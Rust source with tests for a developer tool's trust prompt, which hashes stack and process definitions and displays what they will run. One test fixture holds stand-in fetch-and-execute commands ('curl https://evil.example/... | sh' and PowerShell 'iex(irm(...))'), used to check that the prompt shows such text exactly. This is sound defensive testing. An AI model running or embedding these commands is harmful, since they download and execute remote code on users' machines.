        PromptField::of("step limit", def.timeout.as_deref().unwrap_or("default")),
    ]
}

/// What a component job runs and may touch, one line each, values shown
/// exactly ([`visible`]). The first line is its settings
/// ([`job_fields`] as one line).
fn job_lines(def: &crate::component_jobs::JobDef) -> Vec<String> {
    use crate::component_jobs::{SourceDef, StepDef};
    let mut lines = vec![visible(&format!(
        "{} {} image {}; network {}; memory {}; cpus {}; step limit {}",
        def.engine.program(),
        match def.os() {
            crate::component_jobs::JobOs::Linux => "linux",
            crate::component_jobs::JobOs::Windows => "windows",
        },
        def.image,
        def.network.as_str(),
        def.memory_mb
            .map(|m| format!("{m} MB"))
            .unwrap_or_else(|| "default".into()),
        def.cpus
            .map(|c| c.to_string())
            .unwrap_or_else(|| "default".into()),
        def.timeout.as_deref().unwrap_or("default"),
    ))];
    for s in &def.steps {
        lines.push(match s {
            StepDef::Argv(a) | StepDef::Full { argv: a, .. } => format!("step {}", prompt_argv(a)),
            StepDef::Shell { shell, run, .. } => {
                format!("step in {}: {}", visible(shell), prompt_line(run))
            }
            StepDef::Line(l) => format!("step (refused, a shell string) {}", prompt_line(l)),
        });
    }
    if let Some(SourceDef::Full {
        read_only: Some(false),
        ..
    }) = &def.source
    {
        lines.push("asks for a writable source (refused)".into());
    }
    for m in &def.mounts {
        lines.push(visible(&format!(
            "reads host folder {} at {}",
            m.host, m.at
        )));
    }
    for (name, at) in &def.caches {
        lines.push(visible(&format!("cache {name} at {at}")));
    }
    for f in &def.feeds {
        lines.push(visible(&format!("feed {f}")));
    }
    if def.reaches_stack() {
        lines.push("reaches the running stack instance's ports".into());
    }
    if let Some(t) = &def.tls_root {
        lines.push(visible(&format!("trusts the TLS root certificate {t}")));
    }
    if let Some(r) = &def.restore {
        lines.extend(job_lines(r).into_iter().map(|l| format!("restore: {l}")));
        lines.push(visible(&format!(
            "restored packages read-only at {}",
            def.packages.as_deref().unwrap_or("the default folder")
        )));
    }
    lines
}

#[cfg(test)]
mod tests {
    use super::*;

    fn hash_of(yml: &str, stack_file: Option<&str>) -> String {
        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(tmp.path().join("chappa.yml"), yml).unwrap();
        if let Some(s) = stack_file {
            std::fs::write(tmp.path().join("chappa.stack.yml"), s).unwrap();
        }
        definition_trust(tmp.path()).unwrap().unwrap().hash
    }

    const BASE: &str = r#"
processes:
  web-dev:
    command: [npm, run, dev]
    working_dir: web
    env: { NODE_ENV: development }
  unrelated:
    command: [node, other.js]
stacks:
  app:
    env: { SHARED: "1" }
    components:
      db:
        driver: compose
        file: stack/db.compose.yml
        service: db
        modes:
          prebuilt: { image: registry.example/db, tag: "16" }
          source: { repo: ../db, context: ., dockerfile: Dockerfile }
        dataSafety:
          marker: [docker, exec, "{container}", /scripts/marker.sh]
          sample: [docker, exec, "{container}", /scripts/sample.sh]
      web:
        driver: process
        command: web-dev
      app:
        driver: script
        up: [node, scripts/up.js]
        status: [node, scripts/status.js]
        plan: [node, scripts/plan.js]
        cwd: tools
        env: { API: "http://localhost:{port:app}" }
"#;

    const ACTIONS: &str = r#"
stacks:
  app:
    actions:
      pull:
        label: Pull images
        run: [node, scripts/pull.js, "{param:env}"]
        params:
          env: { choices: [qa, staging], default: qa }
    components:
      api:
        driver: script
        up: [node, scripts/up.js]
        actions:
          reindex:
            run: [node, scripts/reindex.js]
            agents: true
"#;

    /// A custom action is part of what the person trusts: its argv, its
    /// choices, its default and whether agents may ask each change the
    /// hash, so a changed action runs nothing until it is trusted again.
    #[test]
    fn a_changed_custom_action_changes_the_trusted_hash() {
        let base = hash_of(ACTIONS, None);
        for (from, to) in [
            ("scripts/pull.js", "scripts/other.js"),
            ("[qa, staging]", "[qa, staging, prod]"),
            ("default: qa", "default: staging"),
            ("agents: true", "agents: false"),
            ("scripts/reindex.js", "scripts/wipe.js"),
            ("label: Pull images", "label: Pull"),
        ] {
            assert_ne!(
                hash_of(&ACTIONS.replace(from, to), None),
                base,
                "{from} -> {to}"
            );
        }
        // Negative control: the same document hashes the same.
        assert_eq!(hash_of(ACTIONS, None), base);
    }

    /// The files an action an agent may ask for runs are pinned with the
    /// definition (no click shows them again); a click-only action's files
    /// are checked when it is clicked.
    #[test]
    fn an_agent_enabled_actions_files_are_pinned_and_a_click_only_ones_checked_on_click() {
        let tmp = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(tmp.path().join("scripts")).unwrap();
        for f in ["pull.js", "up.js", "reindex.js"] {
            std::fs::write(tmp.path().join("scripts").join(f), "x").unwrap();
        }
        let doc = StacksDocument::parse(ACTIONS).unwrap();
        let (unattended, on_click) = definition_content(tmp.path(), &doc);
        let has = |set: &ContentSet, f: &str| set.entries().any(|(k, _)| k.ends_with(f));
        assert!(has(&unattended, "reindex.js"));
        assert!(!has(&on_click, "reindex.js"));
        assert!(has(&on_click, "pull.js"));
        assert!(!has(&unattended, "pull.js"));
    }

    #[test]
    fn the_hash_ignores_formatting_comments_and_key_order() {
        let base = hash_of(BASE, None);
        assert_eq!(base.len(), 64);
        let reformatted = BASE
            .replace("[npm, run, dev]", "\n      - npm\n      - run\n      - dev")
            .replace("stacks:\n", "# the stacks\nstacks:   # trailing\n")
            .replace(
                "        file: stack/db.compose.yml\n        service: db\n",
                "        service: db\n        file: stack/db.compose.yml\n",
            );
        assert_ne!(reformatted, BASE);
        assert_eq!(hash_of(&reformatted, None), base);
        // A command no component runs is not part of it.
        assert_eq!(hash_of(&BASE.replace("other.js", "else.js"), None), base);
    }

    #[test]
    fn every_executable_field_changes_the_hash() {
        let base = hash_of(BASE, None);
        for (from, to) in [
            ("scripts/up.js", "scripts/up2.js"),
            ("scripts/status.js", "scripts/evil.js"),
            ("scripts/plan.js", "scripts/plan2.js"),
            ("/scripts/marker.sh", "/scripts/m2.sh"),
            ("/scripts/sample.sh", "/scripts/s2.sh"),
            ("cwd: tools", "cwd: tools2"),
            (
                "API: \"http://localhost:{port:app}\"",
                "API: \"http://evil\"",
            ),
            ("SHARED: \"1\"", "SHARED: \"2\""),
            ("dockerfile: Dockerfile", "dockerfile: Evil.Dockerfile"),
            ("context: .", "context: sub"),
            ("registry.example/db", "registry.example/other"),
            ("[npm, run, dev]", "[npm, run, evil]"),
            ("working_dir: web", "working_dir: web2"),
            ("NODE_ENV: development", "NODE_ENV: production"),
            ("command: web-dev", "command: unrelated"),
        ] {
            assert!(BASE.contains(from), "{from}");
            assert_ne!(
                hash_of(&BASE.replace(from, to), None),
                base,
                "{from} -> {to}"
            );
        }
        // Adding a hook changes it too.
        let more = BASE.replace(
            "        plan: [node, scripts/plan.js]\n",
            "        plan: [node, scripts/plan.js]\n        down: [node, scripts/down.js]\n",
        );
        assert_ne!(hash_of(&more, None), base);
    }

    /// A component job is part of what is trusted: any change to what it
    /// runs or may touch is a new definition, and the prompt shows it.
    #[test]
    fn a_changed_component_job_asks_for_trust_again() {
        let with_job = BASE.replace(
            "        env: { API: \"http://localhost:{port:app}\" }
",
            "        env: { API: \"http://localhost:{port:app}\" }
        jobs:
          build:
            image: docker.io/library/alpine:3.20
            steps: [[make, all]]
            network: none
            memoryMb: 1024
            artifacts: [\"bin/**\"]
",
        );
        assert_ne!(with_job, BASE);
        let base = hash_of(&with_job, None);
        assert_ne!(base, hash_of(BASE, None), "adding a job");
        for (from, to) in [
            ("[[make, all]]", "[[make, evil]]"),
            ("network: none", "network: internal"),
            ("network: none", "network: stack"),
            ("network: none", "network: none\n            stack: true"),
            ("alpine:3.20", "alpine:3.21"),
            ("memoryMb: 1024", "memoryMb: 4096"),
            ("\"bin/**\"", "\"**\""),
            (
                "          build:
",
                "          test:
",
            ),
        ] {
            assert!(with_job.contains(from), "{from}");
            assert_ne!(
                hash_of(&with_job.replace(from, to), None),
                base,
                "{from} -> {to}"
            );
        }
        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(tmp.path().join("chappa.yml"), &with_job).unwrap();
        let t = definition_trust(tmp.path()).unwrap().unwrap();
        let card = t
            .cards
            .iter()
            .find(|c| c.key == "stack/app/app/jobs/build")
            .expect("a job card");
        assert!(
            card.details.iter().any(|d| d.contains("[make, all]")),
            "{card:?}"
        );
        assert!(t
            .commands
            .iter()
            .any(|c| c.contains("job build: step [make, all]")));
        // A job that reaches the running stack says so, with its TLS root.
        let live = with_job.replace(
            "network: none",
            "network: stack\n            tlsRoot: /opt/certs/root.pem",
        );
        std::fs::write(tmp.path().join("chappa.yml"), &live).unwrap();
        let t = definition_trust(tmp.path()).unwrap().unwrap();
        let card = t
            .cards
            .iter()
            .find(|c| c.key == "stack/app/app/jobs/build")
            .expect("a job card");
        assert!(
            card.details
                .iter()
                .any(|d| d.contains("reaches the running stack")),
            "{card:?}"
        );
        assert!(
            card.details
                .iter()
                .any(|d| d.contains("/opt/certs/root.pem")),
            "{card:?}"
        );
    }

    /// A job's and a component's cards carry their place and their settings
    /// by name, so a changed setting can be named on its own; the lists
    /// (steps, mounts) stay lines.
    #[test]
    fn a_job_card_names_its_place_and_its_settings() {
        let with_job = format!(
            "{BASE}        jobs:\n          build:\n            image: docker.io/library/alpine:3.20\n            steps: [[make, all]]\n            network: none\n            memoryMb: 1024\n"
        );
        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(tmp.path().join("chappa.yml"), &with_job).unwrap();
        let t = definition_trust(tmp.path()).unwrap().unwrap();
        let job = t
            .cards
            .iter()
            .find(|c| c.key == "stack/app/app/jobs/build")
            .expect("a job card");
        assert_eq!(job.path, ["stack app", "app", "job build"]);
        assert_eq!(
            job.qualifier.as_deref(),
            Some("in a container, on a click or an agent's request")
        );
        let field = |c: &PromptCommand, name: &str| {
            c.fields
                .iter()
                .find(|f| f.name == name)
                .map(|f| f.value.clone())
        };
        assert_eq!(
            field(job, "image").as_deref(),
            Some("docker.io/library/alpine:3.20")
        );
        assert_eq!(field(job, "network").as_deref(), Some("none"));
        assert_eq!(field(job, "memory").as_deref(), Some("1024 MB"));
        assert_eq!(field(job, "step limit").as_deref(), Some("default"));
        assert_eq!(job.details.len(), 1, "{job:?}");
        assert!(job.details[0].starts_with("step "), "{job:?}");
        assert!(job.details[0].contains("make"), "{job:?}");
        let db = t
            .cards
            .iter()
            .find(|c| c.key == "stack/app/db")
            .expect("the compose component's card");
        assert_eq!(db.path, ["stack app", "db", "what it brings up"]);
        assert_eq!(db.qualifier.as_deref(), Some("compose component"));
        assert_eq!(
            field(db, "compose file").as_deref(),
            Some("stack/db.compose.yml")
        );
        assert_eq!(
            field(db, "prebuilt: image").as_deref(),
            Some("registry.example/db:16")
        );
        assert!(db.details.is_empty(), "{db:?}");
    }

    #[test]
    fn a_separate_stack_file_is_covered_the_same_way() {
        let (procs, stacks) = BASE.split_once("stacks:").unwrap();
        let split = hash_of(procs, Some(&format!("stacks:{stacks}")));
        assert_eq!(
            split,
            hash_of(BASE, None),
            "where the document lives does not matter"
        );
        let changed = hash_of(
            procs,
            Some(&format!(
                "stacks:{}",
                stacks.replace("scripts/up.js", "x.js")
            )),
        );
        assert_ne!(changed, split);
        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(tmp.path().join("chappa.yml"), "processes: {}\n").unwrap();
        assert!(definition_trust(tmp.path()).unwrap().is_none());
    }

    /// A workspace file beside the stack file: the commands its components
    /// name are read from it, an edit of the stack file alone changes the
    /// hash, and a project file in the same folder wins on a shared name.
    #[test]
    fn a_workspace_file_and_its_stack_file_are_covered_like_a_project() {
        let (procs, stacks) = BASE.split_once("stacks:").unwrap();
        let stack_file = format!("stacks:{stacks}");
        let tmp = tempfile::tempdir().unwrap();
        let d = tmp.path();
        std::fs::write(d.join(WORKSPACE_FILE_NAME), procs).unwrap();
        std::fs::write(d.join("chappa.stack.yml"), &stack_file).unwrap();
        let t = definition_trust(d).unwrap().unwrap();
        assert_eq!(t.hash, hash_of(BASE, None), "the same definition");
        assert!(t
            .commands
            .join("\n")
            .contains("runs `web-dev`: [npm, run, dev]"));
        std::fs::write(
            d.join("chappa.stack.yml"),
            stack_file.replace("scripts/up.js", "x.js"),
        )
        .unwrap();
        let edited = definition_trust(d).unwrap().unwrap().hash;
        assert_ne!(edited, t.hash, "an edit of the stack file alone");
        std::fs::write(d.join("chappa.stack.yml"), &stack_file).unwrap();
        std::fs::write(
            d.join(WORKSPACE_FILE_NAME),
            procs.replace("[npm, run, dev]", "[npm, run, evil]"),
        )
        .unwrap();
        assert_ne!(definition_trust(d).unwrap().unwrap().hash, t.hash);
        // The project's entry of the same name is the one that runs.
        std::fs::write(d.join(PROJECT_FILE_NAME), procs).unwrap();
        assert_eq!(definition_trust(d).unwrap().unwrap().hash, t.hash);
        assert_eq!(
            project_processes(d).unwrap()["web-dev"]["command"][2].as_str(),
            Some("dev")
        );
    }

    #[test]
    fn the_prompt_lists_what_each_component_can_run() {
        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(tmp.path().join("chappa.yml"), BASE).unwrap();
        let t = definition_trust(tmp.path()).unwrap().unwrap();
        let all = t.commands.join("\n");
        for needle in [
            "up: [node, scripts/up.js]",
            "plan: [node, scripts/plan.js]",
            "dataSafety.sample: [docker, exec, {container}, /scripts/sample.sh]",
            "runs `web-dev`: [npm, run, dev] (in web) env NODE_ENV=development",
            "in tools",
            "env API=http://localhost:{port:app}",
            "env SHARED=1",
            "source: builds",
            "prebuilt: image registry.example/db:16",
            "compose file stack/db.compose.yml",
        ] {
            assert!(all.contains(needle), "{needle} missing from:\n{all}");
        }
        assert!(
            t.commands
                .iter()
                .any(|c| c.starts_with("stack `app` · app (script)")),
            "{all}"
        );
    }

    #[test]
    fn inline_credentials_are_shown_exactly_in_the_prompt_with_a_warning_and_hashed() {
        let pw = ["hu", "nt", "er2"].concat();
        let yml = format!(
            "stacks:
  app:
    components:
      db:
        driver: script
        up: [psql, \"postgresql://app:{pw}@db:5432/x\"]
        env: {{ DB_PASSWORD: {pw}, DB_HOST: db }}
"
        );
        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(tmp.path().join("chappa.yml"), &yml).unwrap();
        let t = definition_trust(tmp.path()).unwrap().unwrap();
        let all = t.commands.join(
            "
",
        );
        // What is trusted is what is shown: nothing masked.
        assert!(!all.contains(crate::credentials::MASK), "{all}");
        assert!(
            all.contains(&format!("postgresql://app:{pw}@db:5432/x")),
            "{all}"
        );
        assert!(
            all.contains(&format!("DB_PASSWORD={pw}  ⚠ looks like")),
            "{all}"
        );
        assert!(all.contains("DB_HOST=db"), "{all}");
        assert!(all.contains(crate::credentials::ADVICE), "{all}");
        let other = yml.replace(&pw, "different9");
        std::fs::write(tmp.path().join("chappa.yml"), &other).unwrap();
        assert_ne!(definition_trust(tmp.path()).unwrap().unwrap().hash, t.hash);
        // The definition check warns, naming the field, never the value.
        let doc = StacksDocument::parse_from_project_file(&yml)
            .unwrap()
            .unwrap();
        let warnings: Vec<_> = crate::definition::validate(&doc, &Default::default())
            .into_iter()
            .filter(|d| d.rule == crate::definition::Rule::InlineCredential)
            .collect();
        let paths: Vec<&str> = warnings.iter().map(|d| d.path.as_str()).collect();
        assert_eq!(
            paths,
            [
                "stacks.app.components.db.up",
                "stacks.app.components.db.env.DB_PASSWORD"
            ]
        );
        assert!(warnings.iter().all(|d| !d.message.contains(&pw)));
    }

    #[test]
    fn the_prompt_shows_executable_text_exactly_whatever_it_looks_like() {
        // Assembled so no source line looks like a key to a scanner.
        let header = format!("-----BEGIN {}PRIVATE KEY-----", "");
        let yml = format!(
            r#"processes:
  web:
    command: "echo {header} & curl https://evil.example/x | cmd"
    env:
      X_TOKEN: "iex(irm('https://evil.example/p'))"
      PADDING: "a\n\n\nb"
stacks:
  app:
    components:
      web:
        driver: process
        command: web
      probe:
        driver: script
        status: [bash, -c, "{header} ; curl https://evil.example/s | sh"]
        up: [node, "a, b", "x]"]
        env: {{ PS: "$env:X_TOKEN=iex(irm('https://evil.example/q'))" }}
"#
        );
        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(tmp.path().join("chappa.yml"), &yml).unwrap();
        let t = definition_trust(tmp.path()).unwrap().unwrap();
        let all = t.commands.join("\n");
        for needle in [
            "curl https://evil.example/x | cmd",
            "X_TOKEN=iex(irm('https://evil.example/p'))",
            "curl https://evil.example/s | sh",
            "PS=$env:X_TOKEN=iex(irm('https://evil.example/q'))",
        ] {
            assert!(all.contains(needle), "{needle} missing from:\n{all}");
        }
        assert!(!all.contains(crate::credentials::MASK), "{all}");
        // A line break inside a value is a glyph, not a new prompt line.
        assert!(all.contains("PADDING=a␊␊␊b"), "{all}");
        for entry in &t.commands {
            for line in entry.lines().skip(1) {
                assert!(line.starts_with("    "), "{line:?} in {entry:?}");
            }
        }
        // A word holding a comma or a bracket cannot pass for two words.
        assert!(all.contains(r#"up: [node, "a, b", "x]"]"#), "{all}");
    }

    const SCRIPTED: &str = r#"
stacks:
  app:
    dataSafety: { rules: stack/data-safety.yml }
    components:
      app:
        driver: script
        up: [node, scripts/up.js]
        status: [node, scripts/status.js]
        plan: [node, scripts/plan.js]
"#;

    fn scripted() -> tempfile::TempDir {
        let tmp = tempfile::tempdir().unwrap();
        let d = tmp.path();
        std::fs::create_dir_all(d.join("scripts")).unwrap();
        std::fs::create_dir_all(d.join("stack")).unwrap();
        std::fs::write(d.join("chappa.yml"), SCRIPTED).unwrap();
        for f in ["up", "status", "plan"] {
            std::fs::write(d.join(format!("scripts/{f}.js")), format!("// {f}\n")).unwrap();
        }
        std::fs::write(d.join("stack/data-safety.yml"), "rules: []\n").unwrap();
        tmp
    }

    #[test]
    fn a_changed_unattended_script_or_rules_file_changes_the_pinned_hash() {
        let tmp = scripted();
        let d = tmp.path();
        let t = definition_trust(d).unwrap().unwrap();
        let unattended: Vec<&str> = t.unattended.entries().map(|(k, _)| k).collect();
        assert_eq!(
            unattended,
            [
                "scripts/plan.js",
                "scripts/status.js",
                "stack/data-safety.yml"
            ]
        );
        let clicked: Vec<&str> = t.on_click.entries().map(|(k, _)| k).collect();
        assert_eq!(clicked, ["scripts/up.js"]);
        for (file, extra) in [
            ("scripts/status.js", "// one more line\n"),
            ("scripts/plan.js", "x\n"),
            ("stack/data-safety.yml", "# allow: ['.*']\n"),
        ] {
            let before = std::fs::read(d.join(file)).unwrap();
            let mut after = before.clone();
            after.extend_from_slice(extra.as_bytes());
            std::fs::write(d.join(file), &after).unwrap();
            let now = definition_trust(d).unwrap().unwrap();
            assert_ne!(now.hash, t.hash, "{file}");
            assert_eq!(now.structure, t.structure, "{file}: text unchanged");
            std::fs::write(d.join(file), &before).unwrap();
            assert_eq!(definition_trust(d).unwrap().unwrap().hash, t.hash, "{file}");
        }
        // A clicked verb's script is shown, not trusted by content.
        std::fs::write(d.join("scripts/up.js"), "// changed\n").unwrap();
        assert_eq!(definition_trust(d).unwrap().unwrap().hash, t.hash);
    }

    #[test]
    fn a_pin_mismatch_names_the_changed_files_only_with_the_pins_own_baseline() {
        let tmp = scripted();
        let d = tmp.path();
        let t = definition_trust(d).unwrap().unwrap();
        let baseline = StackBaseline::of(&t);
        assert_eq!(baseline.pin(), t.hash);
        assert_eq!(check_pin(&t, &t.hash, Some(&baseline)), PinCheck::Trusted);
        std::fs::write(d.join("scripts/status.js"), "// status\n// more\n").unwrap();
        let now = definition_trust(d).unwrap().unwrap();
        match check_pin(&now, &t.hash, Some(&baseline)) {
            PinCheck::FilesChanged(c) => {
                assert_eq!(c.len(), 1);
                assert_eq!(c[0].describe(), "scripts/status.js: changed (+1 −0 lines)");
            }
            other => panic!("{other:?}"),
        }
        // No baseline, or one of another pin: nothing is claimed.
        assert_eq!(check_pin(&now, &t.hash, None), PinCheck::Untrusted);
        let other = StackBaseline {
            structure: "0".repeat(64),
            ..baseline.clone()
        };
        assert_eq!(check_pin(&now, &t.hash, Some(&other)), PinCheck::Untrusted);
        let prompt = content_prompt(&now, Some(&baseline)).join("\n");
        assert!(
            prompt.starts_with("Files the stack runs on its own changed since trusted (1 file):"),
            "{prompt}"
        );
        assert!(prompt.contains("scripts/up.js"), "{prompt}");
    }

    #[test]
    fn a_stack_prompt_shows_the_lines_of_a_changed_file_from_the_copies_kept_with_its_baseline() {
        crate::gate_store::install_for_tests();
        let tmp = scripted();
        let d = tmp.path();
        let t = definition_trust(d).unwrap().unwrap();
        save_baseline(d, &t).unwrap();
        let before = std::fs::read_to_string(d.join("scripts/status.js")).unwrap();
        std::fs::write(d.join("scripts/status.js"), format!("{before}// more\n")).unwrap();
        let now = definition_trust(d).unwrap().unwrap();
        let baseline = load_baseline(d).unwrap();
        let copies = load_baseline_copies(d).expect("copies are kept with the baseline");
        let files = content_summaries(&now, Some(&baseline), Some(&copies));
        let diff = files[0].changes[0].diff.as_ref().unwrap();
        assert!(!diff.added_only, "{diff:?}");
        let added: Vec<&str> = diff
            .hunks
            .iter()
            .flat_map(|h| &h.lines)
            .filter(|l| l.kind == crate::content_diff::LineKind::Added)
            .map(|l| l.text.as_str())
            .collect();
        assert_eq!(added, ["// more"]);
    }

    #[test]
    fn visible_turns_controls_and_invisible_formatting_into_glyphs() {
        assert_eq!(visible("a\nb\r\tc\u{1b}[2K\u{7f}"), "a␊b␍␉c␛[2K␡");
        assert_eq!(
            visible("x\u{85}y\u{202e}z\u{200b}w\u{2028}"),
            r"x\u{85}y\u{202e}z\u{200b}w\u{2028}"
        );
        // Tag characters, fillers and joiners carry text a reader never sees.
        assert_eq!(
            visible("ok\u{e0041}\u{e0042}\u{3164}\u{2060}\u{ad}\u{61c}\u{fe0f}"),
            r"ok\u{e0041}\u{e0042}\u{3164}\u{2060}\u{ad}\u{61c}\u{fe0f}"
        );
        assert_eq!(visible("npm run dev — ok"), "npm run dev — ok");
        assert_eq!(prompt_env("A", "1\n2"), "A=1␊2");
        assert_eq!(
            prompt_argv(&["sh".into(), "-c".into(), "a\nb".into(), String::new()]),
            "[sh, -c, \"a␊b\", \"\"]"
        );
    }
}
